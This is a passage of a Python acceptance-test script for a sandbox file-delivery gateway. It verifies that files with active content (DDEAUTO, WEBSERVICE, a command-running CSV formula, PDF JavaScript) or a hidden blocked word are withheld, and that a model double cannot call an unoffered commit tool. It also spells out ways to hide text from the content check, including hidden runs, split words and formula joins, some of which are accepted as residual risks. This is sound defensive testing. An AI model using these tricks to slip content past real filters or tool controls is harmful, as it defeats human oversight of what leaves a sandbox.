    'emf-as-png.docx': docx(para(run_('hello')), {'word/media/image1.png': struct.pack('<II', 1, 88) + b'\x00' * 32 + b' EMF' + b'\x00' * 44},
                            extra_rels=f'<Relationship Id="rId7" Type="{ODR}/image" Target="media/image1.png"/>'),
}
put_files({f'out/{k}': v for k, v in b1.items()})
counts_b = counts()
for fname in b1:
    s = stage(f'out/{fname}', f'j3b-{R}-{fname}')
    need(s['withheld'] == ['active_content'], f'{fname}: the withheld reasons are {s["withheld"]} (want active_content); the answer {s["res"]!r}, delivered {[f["name"] for f in s["files"]]}')
    need(not s['files'] and not s['delivered_ev'] and not [n for n in member_files() if f'j3b-{R}-{fname}' in n], f'{fname}: the file was delivered')
    need(fname not in (s['res'] or '') and fname not in s['text'], f'{fname}: the answer to the model names the file')
counts_after(counts_b, len(b1), 0, 0)
ok('J3b', f'{len(b1)} files with active content were refused (a docx with a remote template, a docx with DDEAUTO split over three runs, an xlsx with WEBSERVICE, an xlsx with an external workbook reference, a CSV with a formula that '
          f'runs a command, a PDF with /OpenAction /JavaScript, a docx whose image1.png is an EMF): each ended with idp.host/file.withheld {{active_content}}, no member_files row, no delivered event, no file name in the answer; '
          f'the gateway recorded {len(b1)} stage calls and no commit and no discard (the sandbox dropped each stage itself)')

# ------------------------------------------------------------------------------------------------------------------------------- (c) B2, pins, and what must not be refused
STEP[0] = 'J3c'
WORD = 'J2BL' + 'OCK' + R           # never written whole in a message of this script: the files hold it, the member's messages and the tool calls do not
b2 = {
    'hidden-run.docx': docx(para(run_('Quarterly '), run_(WORD, '<w:vanish/>'), run_(' report'))),
    'info-title.pdf': pdf('Quarterly report', info_title=WORD),
    'phone.docx': docx(para(run_('联系电话 13812345678 请回电'))),
    # the same word written as an HTML entity (J2&#66;LOCK): the extractor decodes entities of a Markdown file before the HOST looks at it (design v2 section 4)
    'entity.md': ('# note\n\nthe code is J2&#66;LOCK' + R + '\n').encode('utf-8'),
}
pins = {
    # the word split by a hidden letter: the design keeps this (R1, a deliberate hiding); the same text whole, in the same place, is refused above
    'split-hidden.docx': docx(para(run_('J2BL'), run_('x', '<w:vanish/>'), run_('OCK' + R))),
    'formula.xlsx': xlsx([[('s', 'label'), ('f', '"J2BL"&"OCK' + R + '"')]]),
}
put_files({f'out/{k}': v for k, v in {**b2, **pins}.items()})
sandbox_run(  # pptx with the word in lower case and a style that shows capitals (R2): not refused
    "import zipfile\nsrc=zipfile.ZipFile('out/deck.pptx')\nz=zipfile.ZipFile('out/caps.pptx','w',zipfile.ZIP_DEFLATED)\nfor i in src.infolist():\n    d=src.read(i.filename)\n"
    "    if i.filename=='ppt/slides/slide1.xml':\n        d=d.decode().replace('Revenue up 12.5 percent','j2bl'+'ock" + R + "').replace('<a:rPr lang=\"en-US\" />','<a:rPr lang=\"en-US\" cap=\"all\" />').encode()\n"
    "    z.writestr(i,d)\nz.close()\n")
# what looks like the rules' targets and is not: an 18 digit number format, a header with &P, a formula with &, a TOC's bookmark and a date field, a numeric table in a PDF
ok_files = {
    'numfmt.xlsx': xlsx([[('s', '编号'), ('n', '123456789012345678')], [('s', '金额'), ('n', '1234.5')]], header='第 &P 页 &F', numfmt='000000000000000000'),
    'amp.xlsx': xlsx([[('s', '合计'), ('f', '"合计："&SUM(1,2)')], [('s', 'x'), ('f', 'IF(A1="a","yes","no")')]]),
    'toc-date.docx': docx('<w:p><w:bookmarkStart w:id="0" w:name="_Toc185402761"/><w:r><w:t>目录 Heading</w:t></w:r><w:bookmarkEnd w:id="0"/></w:p>'
                          '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> DATE \\@ "yyyy年M月d日" </w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r>'
                          '<w:r><w:t>2026年12月16日</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'),
}
put_files({f'out/{k}': v for k, v in ok_files.items()})
counts_c = counts()
withheld_c = {}
for fname in b2:
    s = stage(f'out/{fname}', f'j3c-{R}-{fname}')
    need(s['withheld'] == ['member_text_blocked'], f'{fname}: the withheld reasons are {s["withheld"]} (want member_text_blocked); the answer {s["res"]!r}, delivered {[f["name"] for f in s["files"]]}')
    need(not s['files'] and not [n for n in member_files() if f'j3c-{R}-{fname}' in n], f'{fname}: the file was delivered')
    withheld_c[fname] = s
# the blocked word is on no surface of the HOST for any of these runs (the files held it; nothing that is written down did)
n_ref = len(withheld_c)
for label, s in withheld_c.items():
    for e_ in s['evs']:
        need(WORD not in json.dumps(e_, ensure_ascii=False), f'{label}: the blocked word is in an event of the run')
    need(WORD not in (s['res'] or '') and WORD not in s['text'], f'{label}: the blocked word is in the answer')
    run = s['run']
    for tbl, cond in (('run_events', f"e.run_id = '{run}'"), ('tool_calls', f"e.run_id = '{run}'")):
        n = sql('idp_host', f"SELECT count(*) FROM {tbl} e WHERE {cond} AND e::text LIKE '%{WORD}%'")
        need(n == '0', f'{label}: {n} rows of {tbl} hold the blocked word')
    for surf, st_js in (('the events API', call(HOST, 'GET', f'/v1/runs/{run}/events?limit=500', DAVE)), ('the tool-calls API', call(HOST, 'GET', f'/v1/runs/{run}/tool-calls', DAVE)),
                        ('the Workspace events', call(WS, 'GET', f'/v1/workspaces/us-ops/runs/{run}/events', DAVE)), ('the Workspace inbox', call(WS, 'GET', '/v1/workspaces/us-ops/inbox?kind=run&status=all', DAVE))):
        need(st_js[0] == 200 and WORD not in json.dumps(st_js[1], ensure_ascii=False), f'{label}: the blocked word is in {surf} (HTTP {st_js[0]})')
n_thr = sql('idp_host', f"SELECT count(*) FROM thread_messages e WHERE e::text LIKE '%{WORD}%'")
need(n_thr == '0', f'{n_thr} rows of thread_messages hold the blocked word')
counts_after(counts_c, n_ref, 0, n_ref)   # a stage for each, no commit, and the HOST discarded each of the files it refused itself
# pins: delivered
pin_names = {}
for fname in list(pins) + ['caps.pptx']:
    s = stage(f'out/{fname}', f'j3c-{R}-{fname}')
    need(not s['withheld'] and len(s['files']) == 1, f'the pin {fname} was refused ({s["withheld"]}) or not delivered: {s["res"]!r} (the residual risks the design keeps are delivered)')
    pin_names[fname] = s['files'][0]['name']
for fname in ok_files:
    s = stage(f'out/{fname}', f'j3c-{R}-{fname}')
    need(not s['withheld'] and len(s['files']) == 1, f'{fname} was refused ({s["withheld"]}): a false refusal with the redactions on; the answer {s["res"]!r}')
    pin_names[fname] = s['files'][0]['name']
pdfn = export_md('# 报表\n\n| 项目 | 编号 | 金额 |\n|---|---|---|\n| 甲 | 000000000000000000 | 1,234,567.89 |\n| 乙 | 20261216 | 999.00 |\n\n页脚：第 1 页\n', f'j3c-{R}-numbers')
need(not pdfn['withheld'] and len(pdfn['files']) == 1, f'the PDF with a table of numbers was refused ({pdfn["withheld"]}): {pdfn["res"]!r}')
# the same entity in the text of a document_export: the renderer (md2pdf --export) does not decode it, so the PDF carries the characters of the entity and not the word: delivered, and not a leak
ent = export_md(f'# note\n\nthe code is J2&#66;LOCK{R}\n', f'j3c-{R}-entity')
need(not ent['withheld'] and len(ent['files']) == 1 and BLOCK not in pdftext(download(ent['files'][0]['id'])), f'the entity in a document_export: withheld {ent["withheld"]}, delivered {[f["name"] for f in ent["files"]]}')
n_fp = len(pin_names) + 1
ok('J3c', f'{n_ref} files were refused by the HOST\'s own check (the blocked word only in a hidden run of a docx; only in a PDF\'s Info title; written as an HTML entity in a Markdown file; a phone number in a docx): '
          f'idp.host/file.withheld {{member_text_blocked}}, nothing delivered, a discard at the gateway for each ({n_ref}), and the word is on none of the events, the tool-calls, the Workspace events and inbox, '
          f'the rows of run_events, tool_calls and thread_messages. The residual risks of design v2 section 10 are delivered, as the design says (a word split by a hidden letter, a formula that joins it, a lower case word '
          f'under cap="all"; and an entity in a document_export, which md2pdf --export does not decode, so the PDF holds no word), and so are {n_fp - 3} files that look like what the rules refuse (an 18 digit number format, a header with &P, a formula with &, a TOC bookmark, a date field, a PDF table of numbers) with the redactions on: no false refusal')

# ------------------------------------------------------------------------------------------------------------------------------- (d) protocol
STEP[0] = 'J3d'
# 1. the model is never offered the tools, and a call it makes by name is no tool of the run's
rd, _ = ask('call: sandbox_delivery_commit {"stage":"' + 'a' * 32 + '","sha256":"' + 'b' * 64 + f'","name":"x-{R}.docx","target":"output"}}')
done(rd)
need('not offered' in text_of(events(rd)) and not tool_results(events(rd), 'sandbox_delivery'), f'the model double could call the commit tool: {text_of(events(rd))!r}')
# 2. the gateway: another client does not see the tools and cannot call them; the HOST's client sees them
ctx = ssl.create_default_context(cafile=CFG['ca'])
kc = urllib.request.build_opener(urllib.request.ProxyHandler({}), urllib.request.HTTPSHandler(context=ctx))
gw = urllib.request.build_opener(urllib.request.ProxyHandler({}))
X, AT = 'urn:ietf:params:oauth:grant-type:token-exchange', 'urn:ietf:params:oauth:token-type:access_token'
META = {'io.modelcontextprotocol/protocolVersion': '2026-07-28', 'io.modelcontextprotocol/clientInfo': {'name': 'idp-telos-acceptance', 'version': '1'}, 'io.modelcontextprotocol/clientCapabilities': {}}
cl = json.load(open(CFG['clients_file']))


def kc_post(form):
    try:
        with kc.open(urllib.request.Request(CFG['issuer'] + '/protocol/openid-connect/token', urllib.parse.urlencode(form).encode()), timeout=20) as r:
            return r.status, json.loads(r.read() or b'{}')
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read() or b'{}')


def rpc(token, method, params):
    name = params.get('name', '')
    body = json.dumps({'jsonrpc': '2.0', 'id': 1, 'method': method, 'params': {**params, '_meta': META}}).encode()
    headers = {'Host': urllib.parse.urlparse(CFG['gateway_audience']).netloc, 'Authorization': 'Bearer ' + token, 'Content-Type': 'application/json',
               'Accept': 'application/json, text/event-stream', 'MCP-Protocol-Version': '2026-07-28', 'Mcp-Method': method}
    if name:
        headers['Mcp-Name'] = name
    try:
        with gw.open(urllib.request.Request(CFG['gateway_url'], body, headers), timeout=60) as r:
            return json.loads(r.read())
    except urllib.error.HTTPError as e:
        return {'http_error': e.code, 'body': e.read()[:300].decode('utf-8', 'replace')}


st, bob = kc_post({'grant_type': 'password', 'client_id': 'e2e-cli', 'client_secret': cl['e2e-cli'], 'username': 'dave', 'password': cl['users']['dave']})
need(st == 200, f'dave signs in: {bob}')
st, actor = kc_post({'grant_type': 'client_credentials', 'client_id': 'idp-host', 'client_secret': cl['idp-host']})
need(st == 200, f'the HOST\'s actor token: {actor}')
st, host_tok = kc_post({'grant_type': X, 'client_id': 'idp-host', 'client_secret': cl['idp-host'], 'subject_token': bob['access_token'], 'subject_token_type': AT, 'audience': CFG['gateway_audience'],
                        'actor_token': actor['access_token'], 'actor_token_type': AT})
need(st == 200, f'exchange as idp-host: {host_tok.get("error_description", host_tok)}')
st, probe_tok = kc_post({'grant_type': X, 'client_id': 'idp-probe', 'client_secret': cl['idp-probe'], 'subject_token': bob['access_token'], 'subject_token_type': AT, 'audience': CFG['gateway_audience']})
need(st == 200, f'exchange as idp-probe: {probe_tok.get("error_description", probe_tok)}')


def tool_names(token):
    out = rpc(token, 'tools/list', {})
    need('result' in out, f'tools/list: {out}')
    return sorted(t['name'] for t in out['result']['tools'])


host_tools, probe_tools = tool_names(host_tok['access_token']), tool_names(probe_tok['access_token'])
need(COMMIT in host_tools and DISCARD in host_tools, f'the HOST\'s client does not see the delivery tools at the gateway: {host_tools}')
need('sandbox__sandbox_run' in probe_tools and not [t for t in probe_tools if 'delivery' in t], f'another client of the gateway sees {[t for t in probe_tools if "delivery" in t]} (its tools: {probe_tools})')
direct = rpc(probe_tok['access_token'], 'tools/call', {'name': COMMIT, 'arguments': {'stage': 'a' * 32, 'sha256': 'b' * 64, 'name': 'x.docx', 'target': 'output'}})
need('error' in direct or 'http_error' in direct or (direct.get('result') or {}).get('isError'), f'another client called the commit tool and was answered: {json.dumps(direct)[:300]}')
need(not (direct.get('result') or {}).get('structuredContent'), f'another client got a result from the commit tool: {json.dumps(direct)[:300]}')
need('stage_gone' not in json.dumps(direct) and 'no_delivery' not in json.dumps(direct), f'the commit tool of the sandbox answered another client: {json.dumps(direct)[:300]}')
ok_log = [l for l in logs('sandbox').splitlines() if 'sandbox_delivery_commit' in l]
need(not any(f'x-{R}.docx' in l for l in ok_log), 'the sandbox saw a commit for the name of the refused calls')
# 3. the step-limit salvage: a docx that hides the word, staged by the salvage, refused by the check, and nothing delivered
rc, _ = ask('call: sandbox_create {}', action='salv')
done(rc)
mw = re.search(r'workspace ([0-9a-f]{32}) created', ' '.join(tool_results(events(rc), 'sandbox_create')))
need(mw, 'the workspace of the salvage run was not made')
# the salvage delivers an office file only when `officecli validate` passes it (D41): the file is made by officecli, then a paragraph with a hidden run that holds the word is put in
# (the word is joined in the sandbox's own code, so that no message of the member holds it)
salv_code = ("set -e\nmkdir -p out && rm -f out/salv.docx\nofficecli create out/salv.docx >/dev/null\nofficecli add out/salv.docx / --type paragraph --prop text=Quarterly >/dev/null\n"
             "python3 - <<'PY'\nimport zipfile\nw='J2BL'+'OCK'+'" + R + "'\nsrc=zipfile.ZipFile('out/salv.docx')\nz=zipfile.ZipFile('out/salv2.docx','w',zipfile.ZIP_DEFLATED)\n"
             "for i in src.infolist():\n    d=src.read(i.filename)\n    if i.filename=='word/document.xml':\n"
             "        d=d.decode()\n        k=d.find('<w:sectPr')\n        k=k if k>=0 else d.find('</w:body>')\n"
             "        d=(d[:k]+'<w:p><w:r><w:rPr><w:vanish/></w:rPr><w:t>'+w+'</w:t></w:r></w:p>'+d[k:]).encode()\n    z.writestr(i,d)\nz.close()\n"
             "import os\nos.replace('out/salv2.docx','out/salv.docx')\nPY\nofficecli validate out/salv.docx\n")
counts_d = stable_counts()
run_s, _ = ask('loop: sandbox_run ' + json.dumps({'workspaceId': mw.group(1), 'language': 'office', 'code': salv_code}), action='salv')
rs = wait(run_s, 200)
evs_s = events(run_s)
need(rs.get('failureCode') == 'STEP_LIMIT', f'the salvage run ended {rs["status"]} {rs.get("failureCode")} (want STEP_LIMIT)')
need(not delivered(run_s) and not custom(evs_s, 'idp.host/file.delivered') and not [n for n in member_files() if 'salv' in n], 'the salvage delivered the file that holds the blocked word')
need(custom(evs_s, 'idp.host/file.withheld') and all(w.get('reason') == 'member_text_blocked' for w in custom(evs_s, 'idp.host/file.withheld')), f'the salvage left no file.withheld {{member_text_blocked}}: {custom(evs_s, "idp.host/file.withheld")}; the run ended {rs.get("status")} {rs.get("failureCode")}; its custom events: {[e.get("name") for e in evs_s if e.get("type") == "CUSTOM"]}; tool results: {[r[:120] for r in tool_results(evs_s, "sandbox")]}; text {text_of(evs_s)[:200]!r}')
for e_ in evs_s:
    need(WORD not in json.dumps(e_, ensure_ascii=False), 'the blocked word is in an event of the salvage run')
counts_after(counts_d, 1, 0, 1)    # the salvage staged the file, the HOST refused it and discarded it, and nothing was committed
t0 = time.time()
while True:
    refused = [i for i in invocations() if i['id'] > BASE_ID and i.get('tool') == COMMIT and str(i.get('decision', '')).upper() == 'DENY']
    if refused or time.time() - t0 > 30:
        break
    time.sleep(1)
need(refused and all(i.get('client') != 'idp-host' for i in refused), f'the gateway has no record of the refusal of the other client\'s call of the commit tool: {refused}')
need(WORD not in sql('idp_host', f"SELECT string_agg(e::text, ' ') FROM run_events e WHERE e.run_id = '{run_s}'"), 'the blocked word is in run_events of the salvage run')
ok('J3d', f'the model double was never offered the commit tool and its own call of it was "not offered"; at the gateway the HOST\'s client lists the commit and discard tools ({len(host_tools)} tools) and another client (idp-probe, the same member and role) lists none of them '
          f'({len(probe_tools)} tools) and is refused when it calls the commit tool; the step-limit salvage of a run with maxSteps 2 staged a docx that hides the blocked word in a vanish run, the HOST refused it and the run ended STEP_LIMIT with '
          f'idp.host/file.withheld {{member_text_blocked}}, no delivered event, no member_files row, and the word is in no event nor run_events row')

# ------------------------------------------------------------------------------------------------------------------------------- (e) M12: the ingest sandbox's catalogue does not move
STEP[0] = 'J3e'
servers = want(200, call(CFG['registry'], 'GET', '/api/v1/servers', CFG['ingest_reviewer_token']), 'the system tenant\'s servers at the registry')['items']
ing = [x for x in servers if x.get('targetName') == 'ingest']
need(len(ing) == 1, f'the system tenant has {len(ing)} servers named ingest')
ing = ing[0]
names = sorted(ing.get('toolNames') or [])
need(ing.get('lifecycle') == 'APPROVED' and ing.get('approvedDigest') == ing.get('snapshotDigest') == CFG['ingest_digest'],
     f'the ingest sandbox\'s catalogue is {ing.get("lifecycle")}, approved {ing.get("approvedDigest")}, discovered {ing.get("snapshotDigest")}; at set-up it was {CFG["ingest_digest"]}')
need(names and not [n for n in names if 'delivery' in n] and {'sandbox_create', 'sandbox_import_file', 'sandbox_run', 'sandbox_export_file', 'sandbox_delete'} <= set(names), f'the ingest sandbox\'s tools: {names}')
mine = [x for x in want(200, call(CFG['registry'], 'GET', '/api/v1/servers', CFG['registry_token']), 'the members\' tenant\'s servers at the registry')['items'] if x.get('targetName') == 'sandbox']
need(len(mine) == 1 and mine[0].get('lifecycle') == 'APPROVED' and {'sandbox_delivery_commit', 'sandbox_delivery_discard'} <= set(mine[0].get('toolNames') or []),
     f'the interactive sandbox\'s approved catalogue has no delivery tools (the control of this step would be vacuous): {mine and mine[0].get("toolNames")}')
now = ing['approvedDigest']
ok('J3e', f'the approved catalogue of the ingest sandbox at the system gateway (APPROVED, approved and discovered digest the same) has the digest it had at set-up ({now[:19]}) and its {len(names)} tools ({", ".join(names)}) hold no delivery tool, while the interactive sandbox\'s approved catalogue has the two: the flag stays off on the ingest sandbox (idp-sandbox D44)')
